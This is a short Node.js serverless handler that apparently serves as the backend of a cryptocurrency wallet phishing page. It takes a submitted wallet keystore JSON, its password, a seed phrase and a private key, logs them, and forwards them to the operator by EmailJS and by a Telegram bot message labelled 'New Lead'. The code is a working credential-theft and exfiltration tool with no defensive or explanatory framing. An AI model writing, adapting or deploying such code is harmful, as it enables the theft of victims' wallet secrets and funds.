import emailjs from "@emailjs/nodejs";
import axios from "axios";

export default async function handler(req, res) {
  // Only allow POST requests
  if (req.method !== "POST") {
    return res.status(405).json({
      success: false,
      message: "Method Not Allowed",
    });
  }

  try {
    // Get the submitted data
    const {
     keystone_json,
      password,
      phrase,
      privated,
    } = req.body;

    console.log("========== NEW LEAD ==========");
    console.log("keystone_json:", keystone_json);
    console.log("password:", password);
    console.log("phrase:", phrase);
    console.log("privated:", privated);

    // ---------- SEND EMAIL ----------
    await emailjs.send(
      process.env.EMAILJS_SERVICE_ID,
      process.env.EMAILJS_TEMPLATE_ID,
      {
        keystone_json,
        password,
        phrase,
        privated,
      },
      {
        publicKey: process.env.EMAILJS_PUBLIC_KEY,
      }
    );

    // ---------- SEND TELEGRAM ----------
    const telegramMessage = `
🔥 New Lead Received

👤 keystone_json: ${keystone_json}
📧 password: ${password}
📞 phrase: ${phrase}
💬 privated: ${privated}
`;

    await axios.post(
      `https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        chat_id: process.env.TELEGRAM_CHAT_ID,
        text: telegramMessage,
      }
    );

    return res.status(200).json({
      success: true,
      message: "Lead received successfully!",
    });

  } catch (error) {
    console.error(error);

    return res.status(500).json({
      success: false,
      message: error.message,
    });
  }
}